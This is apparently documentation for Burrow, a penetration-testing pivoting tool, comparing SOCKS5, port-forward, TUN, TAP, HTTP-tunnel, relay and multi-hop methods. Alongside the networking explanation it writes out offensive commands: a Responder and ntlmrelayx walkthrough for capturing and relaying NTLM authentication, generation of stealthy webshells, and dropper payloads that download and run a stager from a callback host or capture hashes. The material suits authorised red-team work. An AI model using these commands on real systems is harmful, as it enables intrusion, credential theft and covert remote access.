# Pivoting Methods

This is the core of what Burrow does — getting your traffic from your machine to the target network through a compromised host. There are nine methods, each operating at a different network layer, each with distinct capabilities and trade-offs.

## The Network Layer Model (Why It Matters)

Every pivoting method operates at a specific network layer. Understanding the layers tells you immediately what kind of traffic will and won't work through each method.

```
┌────────────────────────────────────────────────────────────────────┐
│                                                                    │
│  LAYER 4 — TCP Connections                                         │
│  ┌──────────────────────────────────────────────────────────────┐  │
│  │ SOCKS5, Port Forwards, Reverse Forward, HTTP Tunnel,       │  │
│  │ HTTP Proxy, Relay                                            │  │
│  │                                                              │  │
│  │ What flows: Individual TCP connections only                  │  │
│  │ What's missing: UDP, ICMP, broadcast, multicast, raw IP     │  │
│  │ Root required: None                                          │  │
│  └──────────────────────────────────────────────────────────────┘  │
│                                                                    │
│  LAYER 3 — IP Packets                                              │
│  ┌──────────────────────────────────────────────────────────────┐  │
│  │ TUN Mode                                                    │  │
│  │                                                              │  │
│  │ What flows: TCP + UDP + ICMP + any IP protocol               │  │
│  │ What's missing: Broadcast, multicast, ARP, raw Ethernet     │  │
│  │ Root required: Server only (agent uses userspace netstack)   │  │
│  └──────────────────────────────────────────────────────────────┘  │
│                                                                    │
│  LAYER 2 — Ethernet Frames                                         │
│  ┌──────────────────────────────────────────────────────────────┐  │
│  │ TAP Mode                                                    │  │
│  │                                                              │  │
│  │ What flows: Everything — TCP, UDP, ICMP, ARP, broadcast,    │  │
│  │             multicast, LLMNR, NBT-NS, mDNS, 802.1Q, etc.     │  │
│  │ What's missing: Nothing (full L2 visibility)                │  │
│  │ Root required: Both sides (agent needs AF_PACKET raw socket) │  │
│  └──────────────────────────────────────────────────────────────┘  │
│                                                                    │
└────────────────────────────────────────────────────────────────────┘

          Each layer includes everything above it.
       L3 carries all L4 traffic. L2 carries all L3 and L4 traffic.
```

The practical impact:

| Traffic Type | L4 (SOCKS5) | L3 (TUN) | L2 (TAP) |
|---|---|---|---|
| TCP connections | Yes | Yes | Yes |
| nmap SYN scan (-sS) | No (use -sT) | Yes | Yes |
| UDP services (DNS, SNMP) | RFC 1928 `UDP ASSOCIATE` (tool-dependent) | Yes | Yes |
| Ping (ICMP) | No | Yes | Yes |
| DNS resolution | Manual config | Yes (native) | Yes (native) |
| LLMNR/NBT-NS broadcast | No | No | Yes |
| ARP | No | No | Yes |
| Responder poisoning | No | No | Yes |
| DHCP | No | No | Yes |

---

## Method 1: SOCKS5 Proxy

**Layer:** 4 (TCP only)
**Root:** No
**Setup time:** 5 seconds
**Inspired by:** [SocksOverRDP](https://github.com/nccgroup/SocksOverRDP) — SOCKS tunneling through constrained egress channels
**Best for:** General-purpose TCP access to internal network

### What It Is

A SOCKS5 proxy server on your machine that routes TCP connections through the agent. Your tools connect to the proxy, the proxy tells the agent "connect to X:Y", the agent makes the connection, and data flows back.

### Setup in Burrow

```
1. TUI: Select session → Enter → Ctrl+S
2. SOCKS5 starts on 127.0.0.1:1080
```

### How To Use It

**proxychains (wraps any tool):**
```bash
# /etc/proxychains4.conf:
# socks5 127.0.0.1 1080

proxychains nmap -sT -Pn 10.0.0.0/24
proxychains crackmapexec smb 10.0.0.0/24
proxychains evil-winrm -i 10.0.0.5 -u admin -p Password1
```

**Tools with native SOCKS5 support:**
```bash
curl --socks5 127.0.0.1:1080 http://10.0.0.5/
impacket-secretsdump -socks5 127.0.0.1:1080 domain/admin@10.0.0.5
```

**Firefox:** Settings → Network → Manual Proxy → SOCKS Host: 127.0.0.1, Port: 1080

### What Works

- Port scanning: `nmap -sT` (connect scan — NOT SYN scan)
- Web: Burp Suite, Firefox, curl
- SMB: smbclient, crackmapexec, impacket tools
- RDP: xfreerdp (with proxy settings)
- WinRM: evil-winrm via proxychains
- SSH: `ssh -o ProxyCommand='ncat --proxy-type socks5 --proxy 127.0.0.1:1080 %h %p'`
- LDAP: ldapsearch, BloodHound collectors (via proxychains)

### What Doesn't Work

- **SYN scans** — SOCKS5 is TCP connect only, no raw packets
- **Ping** — ICMP doesn't go through TCP proxies
- **Responder/ntlmrelayx capture** — no broadcast visibility
- **UDP tools via proxychains** — most tools don't implement SOCKS5 UDP ASSOCIATE

### SOCKS5 UDP Support

Burrow's SOCKS5 implementation supports UDP ASSOCIATE (RFC 1928). When routing through an agent, UDP datagrams are tunneled via the yamux session. In standalone mode (no agent), UDP is relayed directly.

In practice, most tools (proxychains, curl, etc.) only use SOCKS5 for TCP CONNECT, not UDP ASSOCIATE. For UDP tools that do support it (some nmap configurations, custom scripts), Burrow will relay the traffic. For reliable UDP across all tools, use TUN mode instead.

### When To Choose SOCKS5

Always start here unless you specifically need UDP, ICMP, or broadcast. It's the lightest option, needs no root, and works with the widest range of tools via proxychains.

---

## Method 2: Port Forwarding

**Layer:** 4 (TCP on session tunnels; TCP + `-p udp` on standalone `burrow tunnel local/remote`)
**Root:** No
**Setup time:** 10 seconds
**Best for:** Dedicated access to one specific service or `relay` session chaining

### What It Is

A direct mapping: local port → remote target (`local`), agent port → operator target (`remote`), or agent port → server session relay (`relay` via `StreamAgentRelay` `0x08`). Standalone CLI commands (`burrow tunnel local` / `burrow tunnel remote`) also support UDP forwarding via `-p udp`.

### Setup in Burrow

```
TUI: Detail view → t → Space to cycle Direction (remote / relay / local)
  Listen: 127.0.0.1:3389
  Remote: 10.0.0.5:3389

Now 127.0.0.1:3389 reaches the internal RDP server.
```

### Local vs Remote vs Relay

**Local forward:** Listen on YOUR machine, forward through agent to target.
```
Your Machine:3389 ──► Agent ──► Target:3389
```

**Remote forward:** Listen on the AGENT machine, forward back to your machine.
```
Internal Client ──► Agent:8080 ──► Your Machine:8080
```

**Relay forward:** Listen on the AGENT machine so a downstream `burrow agent` can connect through it directly to your server with end-to-end TLS/mTLS (`StreamAgentRelay` `0x08`).

### Port Forwards vs SOCKS5

| | Port Forward | SOCKS5 |
|---|---|---|
| Setup | Per-service | One-time |
| Tool config | None (connect to localhost) | Proxychains or native proxy |
| Multiple targets | One tunnel per target | One proxy for all targets |
| Reverse / relay direction | Yes (`remote` and `relay`) | Yes (`rsocks5` for reverse) |
| Protocol | TCP (session) / TCP+UDP (standalone CLI) | TCP + `UDP ASSOCIATE` |

---

## Method 3: TUN Mode (Layer 3 VPN)

**Layer:** 3 (IP — TCP, UDP, ICMP)
**Root:** Linux server only (agent needs no root)
**Setup time:** 30 seconds
**Inspired by:** [ligolo-ng](https://github.com/nicocha30/ligolo-ng) TUN architecture, [gvisor](https://github.com/google/gvisor) userspace netstack, [tun2socks](https://github.com/xjasonlyu/tun2socks) TUN-to-SOCKS conversion pattern
**Best for:** Full network access without per-tool proxy configuration

### What It Is

A virtual network interface on your Linux operator machine (`burrow0`) backed by **gvisor userspace netstack on the server**. When your tools send IP packets into `burrow0`, the server's gvisor netstack terminates each connection and opens a dedicated per-connection `StreamTUNConn` (`0x06`) yamux stream to the agent, which dials the target (`UDPFramedConn` for UDP, `ICMPForwarder` or `HandleICMPEcho` for ICMP).

### How It Works (Under The Hood)

```
┌─ YOUR MACHINE (SERVER) ──────────────────────────────────────────┐
│                                                                  │
│  Tool (nmap) sends packet to 10.0.0.5                            │
│       │                                                          │
│       ▼                                                          │
│  Kernel routing table: 10.0.0.0/24 → dev burrow0                │
│       │                                                          │
│       ▼                                                          │
│  burrow0 (TUN interface, IP: 240.0.0.1/32)                      │
│       │                                                          │
│       ▼                                                          │
│  gvisor userspace netstack (on server) terminates IP packet      │
│  and opens a dedicated StreamTUNConn (0x06) yamux stream         │
└──────┼───────────────────────────────────────────────────────────┘
       │
       │ StreamTUNConn (0x06) per TCP/UDP/ICMP flow
       │
┌──────▼─ AGENT (no root required) ────────────────────────────────┐
│                                                                  │
│  Agent receives StreamTUNConn stream and dials real target:      │
│    • TCP  → net.Dial("tcp", "10.0.0.5:445")                      │
│    • UDP  → net.Dial("udp", ...) via length-prefixed frames      │
│    • ICMP → raw ICMP (if privileged) or TCP-probe echo fallback  │
│                                                                  │
└──────────────────────────────────────────────────────────────────┘
```

Because connections are dialed from the agent:
- Your source IP on the target network is the agent's IP, not `240.0.0.1`
- No IP forwarding or root privileges are required on the agent

### Setup in Burrow

```bash
# 1. Start server with root on Linux (needed for TUN interface creation)
sudo burrow server --listen 0.0.0.0:11601 --tui

# 2. Agent connects (no root needed on agent for TUN)
./burrow agent --connect YOUR_IP:11601 --fp AB:CD:EF:01

# 3. In TUI: Ctrl+T to start TUN + add subnet route (e.g. 10.0.0.0/24)
# 4. Use tools natively — no proxychains needed
nmap -sS -Pn 10.0.0.5
ping 10.0.0.5
dig @10.0.0.1 domain.local
```

### What Works That SOCKS5 Can't Do

- **SYN scans** (`nmap -sS`) — handled by server-side gvisor netstack
- **UDP services** — DNS resolution, SNMP polling, TFTP, NTP
- **ICMP** — ping sweeps
- **Any tool natively** — no proxychains, no proxy configuration

### What Still Doesn't Work

- **Broadcast/multicast** — LLMNR, NBT-NS, mDNS, ARP (requires Layer 2 TAP)

### The Magic IP Range

TUN uses the `240.0.0.0/4` reserved IP range (`burrow0` gets `240.0.0.1/32`) and adds kernel routes directing target subnets through `burrow0`.

### TUN vs SOCKS5

| | SOCKS5 | TUN |
|---|---|---|
| TCP | Yes | Yes |
| UDP | `UDP ASSOCIATE` only | Yes (native) |
| ICMP | No | Yes |
| SYN scan | No | Yes |
| Root needed | No | Linux server only |
| Tool config | Proxychains or native | None — native routing |
| Overhead | Low | Medium |
| Bandwidth | High | High |

**When To Choose TUN:** When you need UDP (DNS, SNMP), ICMP (ping), or SYN scans. When you're tired of proxychains. When you want tools to work exactly as if your machine is on the network.

---

## Method 4: TAP Mode (Layer 2 Bridge)

**Layer:** 2 (Ethernet — everything)
**Root:** Both sides (server creates TAP interface; agent opens AF_PACKET raw socket with promiscuous mode)
**Setup time:** 30 seconds (Ctrl+A, confirm IP, done)
**Inspired by:** [ligolo-ng](https://github.com/nicocha30/ligolo-ng) TAP architecture, [gvisor](https://github.com/google/gvisor) userspace netstack, [water](https://github.com/songgao/water) TUN/TAP interface
**Best for:** Broadcast-dependent attacks (Responder, ntlmrelayx, mitm6), getting an IP on the target subnet

### What It Is

A virtual Ethernet interface on your machine (`burrow-tap0`) that gives you an IP address on the target network's subnet. The agent opens an AF_PACKET raw socket (`SOCK_RAW`) on its network interface with promiscuous mode enabled — this requires root or `CAP_NET_RAW` on the agent. Ethernet frames from your TAP are forwarded through the tunnel and injected onto the wire via the raw socket; frames from the wire are captured and forwarded back to your TAP interface.

When you press `Ctrl+A`, Burrow prompts you for the IP address and route. It pre-fills both from the agent's subnet (e.g., `10.10.10.200/24` and `10.10.10.0/24`). You verify the IP is unused, hit Enter, and the TAP interface is created, configured, and routed — all in one step.

### How It Works (Under The Hood)

```
┌─ YOUR MACHINE ──────────────────────────────────────────────────┐
│                                                                  │
│  Responder / ntlmrelayx listen on burrow-tap0                    │
│       │                                                          │
│       ▼                                                          │
│  burrow-tap0 (TAP interface)                                     │
│  IP: 10.10.10.200/24 (assigned by Burrow from Ctrl+A prompt)    │
│       │ Ethernet frames                                          │
│       ▼                                                          │
│  Burrow reads full Ethernet frames and sends them via yamux      │
└──────┼───────────────────────────────────────────────────────────┘
       │
       │ [length][Ethernet frame] over yamux
       │
┌──────▼─ AGENT (root/CAP_NET_RAW required for AF_PACKET) ──────────┐
│                                                                  │
│  AF_PACKET raw socket (SOCK_RAW, promiscuous mode)               │
│       │                                                          │
│       ▼                                                          │
│  Injects Ethernet frames directly onto the wire                  │
│  Captures all Ethernet frames from the wire (promiscuous)        │
│  Forwards captured frames back through tunnel to operator TAP    │
│                                                                  │
└──────────────────────────────────────────────────────────────────┘
```

### Why TAP Is Different From Everything Else

The fundamental difference is what gets forwarded:

```
SOCKS5:  "Connect me to 10.0.0.5 port 445"
         → Agent makes a new TCP connection to 10.0.0.5:445
         → Only YOUR traffic, only TCP, only what you explicitly request

TUN:     [IP packet: src=240.0.0.1, dst=10.0.0.5, TCP SYN port 445]
         → Agent processes packet in userspace stack
         → Agent makes a new TCP connection to 10.0.0.5:445
         → YOUR traffic (TCP+UDP+ICMP), routed through agent, no broadcast

TAP:     [Ethernet frame: dst=FF:FF:FF:FF:FF:FF, ARP who-has 10.0.0.1?]
         → Frame injected onto target network wire as-is
         → EVERYONE'S traffic, all protocols, all broadcast/multicast
         → You're on the wire
```

### Setup in Burrow

```bash
# 1. Server with root on Linux (creates the TAP interface)
sudo burrow server --listen 0.0.0.0:11601 --tui

# 2. Agent (root / CAP_NET_RAW on Linux, or Administrator + TAP adapter on Windows)
sudo ./burrow agent --connect YOUR_IP:11601 --fp AB:CD:EF:01

# 3. TUI: Ctrl+A to start TAP — enter unused subnet CIDR (e.g. 10.0.0.200/24)
#    Burrow automatically assigns the IP and subnet route to burrow-tap0
```

### Responder + ntlmrelayx Through TAP

This is the primary use case for TAP mode. Here's exactly how it works:

```
Step 1: Victim's machine sends LLMNR query
        "Who is FILESERVERR?" (broadcast to 224.0.0.252)
              │
Step 2: Agent's raw socket captures broadcast frame
              │
Step 3: Frame forwarded through tunnel to your TAP
              │
Step 4: Responder on burrow-tap0 sees the query
        Responds: "That's me! I'm at 10.0.0.200"
              │
Step 5: Response sent through TAP → tunnel → agent raw socket → wire
              │
Step 6: Victim connects to 10.0.0.200:445 (your TAP IP)
        Sends NTLM authentication
              │
Step 7: NTLM auth arrives on your TAP interface
        ntlmrelayx captures it and relays to LDAP on the DC
```

**Terminal setup:**
```bash
# Terminal 1: Start Responder
sudo responder -I burrow-tap0 -w -d -P

# Terminal 2: Start ntlmrelayx
sudo ntlmrelayx.py -t ldap://10.0.0.1 -l loot -smb2support

# Terminal 3: Monitor
watch -n1 'cat loot/*.html 2>/dev/null | head -50'
```

### Requirements and Limitations

**Requirements:**
- Root/sudo on your Linux operator host (to create the TAP interface)
- Root or `CAP_NET_RAW` on a Linux agent (`AF_PACKET`), or Administrator + TAP adapter on Windows (macOS agent TAP is unsupported)

**Limitations:**
- TAP bridges raw Layer 2 Ethernet frames directly onto the agent's network segment (it does not use gvisor netstack).
- The agent needs to be on the same L2 broadcast domain as the targets.

### TAP vs TUN vs SOCKS5

```
Feature              SOCKS5      TUN         TAP
─────────────────────────────────────────────────────
TCP                  ✓           ✓           ✓
UDP                  UDP Assoc   ✓           ✓
ICMP                 ✗           ✓           ✓
Own IP on subnet     ✗           ✗           ✓
Broadcast / L2       ✗           ✗           ✓
Root (your box)      No          Yes (Linux) Yes (Linux)
Root (agent)         No          No          Yes (raw socket / TAP)
Bandwidth overhead   Low         Medium      Medium
Setup complexity     Simple      Ctrl+T      Ctrl+A
```

---

## Method 5: HTTP Tunnel

**Layer:** 7 (HTTP) wrapping Layer 4 (TCP)
**Root:** No
**Best for:** When the agent has no outbound connectivity, but you can reach its HTTP port
**Inspired by:** [reGeorg](https://github.com/sensepost/reGeorg) (SensePost), [Neo-reGeorg](https://github.com/L-codes/Neo-reGeorg) (L), [pivotnacci](https://github.com/blackarrowsec/pivotnacci) (BlackArrow), [rpivot](https://github.com/klsecs/rpivot) (Kaspersky Lab) — reverse HTTP pivot concept

### What It Is

A web-based tunnel inspired by [reGeorg](https://github.com/sensepost/reGeorg) and [Neo-reGeorg](https://github.com/L-codes/Neo-reGeorg). The HTTP tunnel server runs on the target and provides a SOCKS5 interface on your machine. Traffic is encapsulated in HTTP POST requests.

This solves a fundamentally different problem than the other methods: what if the agent can't connect OUT to you, but you can connect IN to it?

### When You Need It

```
Normal Burrow:     Agent ──► outbound TCP ──► Your Server
                   (agent initiates connection)

HTTP Tunnel:       Your Client ──► inbound HTTP ──► Target Server
                   (YOU initiate connection to the target)
```

Use cases:
- Target is a web server in a DMZ — no outbound Internet access
- You have code execution on the target but all outbound connections are blocked
- The only port open on the target is 80 or 443
- The target is behind a WAF that only passes HTTP

### Setup

```bash
# On the target (HTTP tunnel server) — default secure mode requires --key
./burrow tunnel server --listen 0.0.0.0:8080 --key s3cret --path /api/status

# On your machine (HTTP tunnel client)
./burrow tunnel client \
  --connect http://target:8080/api/status \
  --listen 127.0.0.1:1080 \
  --key s3cret

# Now use SOCKS5 at 127.0.0.1:1080
proxychains nmap -sT 10.0.0.0/24
```

### Limitations

- **TCP only** — inherits SOCKS5 limitations (no UDP, no ICMP)
- **Higher latency** — every data exchange is an HTTP request/response
- **Detection** — persistent HTTP POST traffic to a single endpoint is suspicious
- **Server process** — requires running a server on the target (more visible than an agent)
- **Single direction** — your client connects to the target server (not the other way around)
- **HTTP idle timeout** — sessions are cleaned up after 30 minutes of inactivity

### Modes

**Default (pivotnacci-style):** AES-256-GCM encryption, commands embedded in encrypted cookies, HTML-wrapped responses, always returns 200 OK — no detectable query strings or error codes. `--key` / `-k` is required in this mode.

```bash
# Default secure mode — WAF/DPI resistant
burrow tunnel server --listen 0.0.0.0:443 --key s3cret
burrow tunnel client --connect https://target:443/app --key s3cret
```

**Legacy mode** (`--basic` / `-B`): XOR encoding with `?cmd=` query-param commands and `X-Token` HMAC auth header. Modeled on neo-reGeorg's protocol. Key is optional in this mode.

```bash
# Legacy mode — basic XOR encoding
burrow tunnel server --listen 0.0.0.0:8080 --key s3cret --basic
burrow tunnel client --connect http://target:8080/b --key s3cret --basic
```

### Webshell Deployment

If you can't deploy a binary on the target, generate a webshell that implements the same protocol:

```bash
# Default: secure pivotnacci-style webshell (AES-256-GCM) — --key required
burrow generate webshell --format php --key s3cret -o tunnel.php
burrow generate webshell --format aspx --key s3cret -o tunnel.aspx
burrow generate webshell --format jsp --key s3cret -o tunnel.jsp

# Legacy neo-reGeorg-style webshell (XOR, query params)
burrow generate webshell --format php --key s3cret --basic -o tunnel.php
```

Upload the file to the target's web root, then connect with the tunnel client (using the same mode):

```bash
# Connect to secure webshell (default)
burrow tunnel client --connect http://target/tunnel.php --key s3cret

# Connect to legacy webshell
burrow tunnel client --connect http://target/tunnel.php --key s3cret --basic
```

Webshells contain no identifying comments or tool-specific strings. The key is embedded as a derived constant at generation time.

**Notes:**
- ASPX secure mode requires .NET Core 3.0+ / .NET 5+
- PHP webshells require a single-worker or sticky-session PHP-FPM setup to maintain socket persistence across requests

### Reverse Tunnel

**Layer:** 4 (TCP)
**Root:** No
**Best for:** When the target can't accept inbound connections, but can connect outbound to you
**Inspired by:** [chisel](https://github.com/jpillora/chisel) reverse tunnel architecture, [ngrok](https://ngrok.com) — easy reverse tunnel concept

The reverse tunnel agent connects out to your controller address, and the controller forwards connections to a local target. The control channel requires TLS 1.2 or newer with mutual authentication: the controller verifies the connector's CA chain and full certificate fingerprint, while the connector pins the controller's full certificate fingerprint. Uses exponential backoff for reconnection and keepalive heartbeats to detect dead connections.

```bash
# On the controller host: trust the connector CA and pin its certificate
burrow tunnel reverse --listen 0.0.0.0:8443 --expose 127.0.0.1:2222 \
  --cert server.pem --key server-key.pem --client-ca ca.pem \
  --client-fp FULL_CONNECTOR_SHA256_FINGERPRINT

# On the remote host: present the client certificate and pin the controller
burrow tunnel reverse -c controller.example.com:8443 -r 127.0.0.1:22 \
  --client-cert agent.pem --client-key agent-key.pem \
  --fp FULL_CONTROLLER_SHA256_FINGERPRINT

# With reconnection limits
burrow tunnel reverse -c controller.example.com:8443 -r 127.0.0.1:3389 \
  --client-cert agent.pem --client-key agent-key.pem \
  --fp FULL_CONTROLLER_SHA256_FINGERPRINT --max-retries 20
```

---

## Method 6: HTTP Forward Proxy

**Layer:** 4 (TCP via HTTP CONNECT)
**Root:** No
**Best for:** Routing HTTP/HTTPS traffic through a Burrow session with session-awareness

An HTTP forward proxy with CONNECT support. The `burrow proxy http` CLI runs standalone on the local host (forwarding via the local network stack; run it on a target or combine it with a port forward/session if you need traffic routed through an agent).

```bash
# Start HTTP proxy
burrow proxy http --listen 127.0.0.1:8080

# With authentication
burrow proxy http --listen 127.0.0.1:8080 --auth operator:s3cret
```

Configure tools:

```bash
# Environment variable
HTTP_PROXY=http://operator:s3cret@127.0.0.1:8080 wget http://internal.host/

# curl
curl -x http://operator:s3cret@127.0.0.1:8080 http://internal.host/
```

---

## Method 7: Relay

**Layer:** Any (TCP, UDP, Unix, exec)
**Root:** No (unless binding to privileged ports or using exec)
**Best for:** Bridging protocols, exposing Unix sockets over TCP, piping commands

Socat-style bidirectional relay between two endpoint specs. Not a pivoting method per se — it works standalone without an agent.

```bash
# TCP relay: expose internal service on external port (TLS on by default)
burrow relay tcp-listen:8080 tcp-connect:10.0.0.5:80

# Unix socket to TCP
burrow relay unix-listen:/tmp/relay.sock tcp-connect:db.internal:5432

# UDP relay
burrow relay udp-listen:5353 udp-connect:8.8.8.8:53

# Relay without TLS (use --no-tls to disable; TLS is on by default for tcp-listen/tcp-connect)
burrow relay --no-tls tcp-listen:443 tcp-connect:127.0.0.1:8080

# Pipe command output
burrow relay stdio tcp-connect:10.0.0.1:4444
```

Endpoint spec types: `tcp-listen:<port>`, `tcp-listen:<host>:<port>`, `tcp-connect:<host>:<port>`, `udp-listen:<port>`, `udp-connect:<host>:<port>`, `unix-listen:<path>`, `unix-connect:<path>`, `exec:<command>`, `stdio`.

---

## Method 8: Pivot Chains (Multi-Hop)

**Layer:** 4 (TCP via nested SOCKS5)
**Root:** No
**Best for:** Reaching segmented networks through multiple compromised hosts
**Inspired by:** [chisel](https://github.com/jpillora/chisel) proxy chaining concept

### What It Is

Chaining SOCKS5 proxies to reach a target that isn't directly accessible from the first compromised host.

```
Your Machine ──► Agent 1 (DMZ) ──► Agent 2 (Corp) ──► Target (DC)
     └─ SOCKS5 ────┘  └─ SOCKS5 ────┘  └─ TCP ────┘
```

Each hop uses SOCKS5 CONNECT to establish a tunnel through the next hop. The result is a single TCP stream that traverses all hops.

### TUI Chain Builder (C)

Press `C` in the session detail view to open the SOCKS5 chain builder. Select sessions to add to the chain in order. When you confirm, Burrow starts a **single** chained SOCKS5 listener on `127.0.0.1:1090` (incrementing to `1091`, `1092`, etc. for each additional chain) that forwards traffic sequentially across the selected sessions.

### Multi-Hop Agent Relay Tunnels (`relay`)

For agent-to-agent chaining over the Burrow server, create a `relay` tunnel (`StreamAgentRelay`, `0x08`) on an upstream agent (`listen` address with empty `remote`). Downstream agents can connect to that listening port, and the upstream agent relays the connection back to the Burrow server.

### Standalone `burrow pivot` CLI

You can also establish a standalone multi-hop TCP chain from the CLI:

```bash
burrow pivot --hop 10.0.0.2:22 --hop 10.0.0.3:443 --target 10.0.0.1 -p 8443 --local-port 1080
```

### When You Need It

Network segmentation. Your first agent is in the DMZ, but the domain controller is in a management VLAN only reachable from specific jump hosts. You need to chain through multiple agents to reach it.

### Limitations

- **Additive latency** — each hop adds round-trip time
- **Weakest link bandwidth** — the slowest hop limits total throughput
- **Fragility** — any hop going down kills the entire chain
- **TCP only** — no UDP, ICMP, or broadcast at any hop

---

## Initial Access: Payload Generation

Before any pivoting method works, you need the agent on the target. `burrow generate payload` creates deployment payloads that download and execute the stager.

```bash
# HTA dropper — download via HTTPS and verify the trusted local stager's SHA-256
burrow generate payload --type hta --server 10.0.0.1:11601 --stager build/stager-windows-amd64.exe --fp AB:CD:EF -o payload.hta

# PowerShell in-memory dropper (no file written to disk)
burrow generate payload --type ps1 --server 10.0.0.1:11601 --stager build/stager-windows-amd64.exe --fp AB:CD:EF -o payload.ps1

# VBScript dropper
burrow generate payload --type vbs --server 10.0.0.1:11601 --stager build/stager-windows-amd64.exe -o payload.vbs

# Batch script
burrow generate payload --type bat --server 10.0.0.1:11601 --stager build/stager-windows-amd64.exe -o payload.bat

# SCF file — NTLM hash capture when browsed in Explorer (no stager, just hash capture)
burrow generate payload --type scf --callback 10.0.0.1 -o capture.scf

# LNK — NTLM hash capture via icon path
burrow generate payload --type lnk --callback 10.0.0.1 -o Documents.lnk

# LNK — execution + hash capture combined
burrow generate payload --type lnk --server 10.0.0.1:11601 --stager build/stager-windows-amd64.exe --callback 10.0.0.1 -o Documents.lnk

# DLL hijack — embedded stager (no HTTP server needed)
burrow generate payload --type dll --embed build/stager-windows-amd64.exe --dll-name version.dll -o version.dll

# Shellcode EXE — embedded stager standalone executable
burrow generate payload --type bin --embed build/stager-windows-amd64.exe -o payload.exe
```

Payload types: `hta`, `bat`, `ps1`, `vbs`, `lnk`, `scf`, `dll`, `bin`.

Key flags:
- `--type` — payload format (required)
- `--server` — agent callback address (`host:port`)
- `--fp` — server TLS fingerprint
- `--download-sha256` — expected SHA-256 for a downloaded stager
- `--stager` — trusted local stager used to compute `--download-sha256`
- `--allow-insecure-download` — explicitly allow HTTP while retaining SHA-256 verification
- `--embed` — path to stager binary to embed (no download needed)
- `--callback` — IP for NTLM hash capture (SCF/LNK only)
- `--dll-name` — output DLL filename for DLL hijack payloads
- `-o` — output file path

---

## Decision Flowchart

```
START: What do you need to do?
│
├─► "I need Responder / LLMNR poisoning / L2 attacks"
│       │
│       ├── Have root/admin on BOTH sides? ──► YES ──► TAP MODE (Ctrl+A auto-assigns IP)
│       │                                              ip addr add TARGET_SUBNET_IP/MASK dev burrow-tap0 (optional override)
│       │                                        responder -I burrow-tap0
│       │
│       └── No root? ──► WORKAROUNDS:
│               • Run Inveigh directly on agent (exec command)
│               • Reverse port forward 445 to your ntlmrelayx
│               • Upload Responder to agent and run locally
│
├─► "I need UDP (DNS/SNMP) or ICMP (ping) or SYN scans"
│       │
│       ├── Have root on your machine? ──► YES ──► TUN MODE
│       │                                          Add routes for target networks
│       │                                          Use tools natively
│       │
│       └── No root? ──► WORKAROUNDS:
│               • SOCKS5 + configure DNS manually
│               • Port forward for specific UDP services
│               • Use -sT instead of -sS for nmap
│
├─► "I need TCP access to many internal hosts"
│       │
│       └──► SOCKS5 PROXY
│            proxychains for tools that don't support SOCKS5
│            Native proxy config for tools that do
│
├─► "I need one specific service"
│       │
│       └──► PORT FORWARD
│            No proxy config needed — connect to localhost
│
├─► "Victims need to connect to me"
│       │
│       └──► REVERSE PORT FORWARD
│            Agent listens, forwards to your local port
│            Common for: ntlmrelayx, payload handlers
│
├─► "Agent can't connect outbound"
│       │
│       └──► HTTP TUNNEL
│            Run server on target, client on your machine
│            You initiate connection to target
│
└─► "Multiple network segments to traverse"
        │
        └──► PIVOT CHAINS
             Chain through multiple agents
             Each hop adds latency
```

---

## Combining Methods

Methods aren't mutually exclusive. In a real engagement, you'll often use several simultaneously:

```
┌─ Session 1 (Web Server in DMZ) ────────────────────────────────┐
│                                                                  │
│  SOCKS5 (port 1080) ← for general web app testing               │
│  Port Forward (8443 → internal-app:443) ← for Burp Suite        │
│  Reverse Forward (agent:4444 → your:4444) ← for shell callback  │
│                                                                  │
└──────────────────────────────────────────────────────────────────┘

┌─ Session 2 (Workstation in Corp VLAN) ─────────────────────────┐
│                                                                  │
│  TUN mode ← for nmap scanning the Corp VLAN                     │
│  TAP mode ← for Responder on the Corp VLAN (if both are active) │
│  SOCKS5 (port 1081) ← for impacket tools                        │
│                                                                  │
└──────────────────────────────────────────────────────────────────┘
```

TUN and TAP can run simultaneously on the same session. SOCKS5 can run alongside both. Port forwards are independent of everything else. Use whatever combination the situation demands.
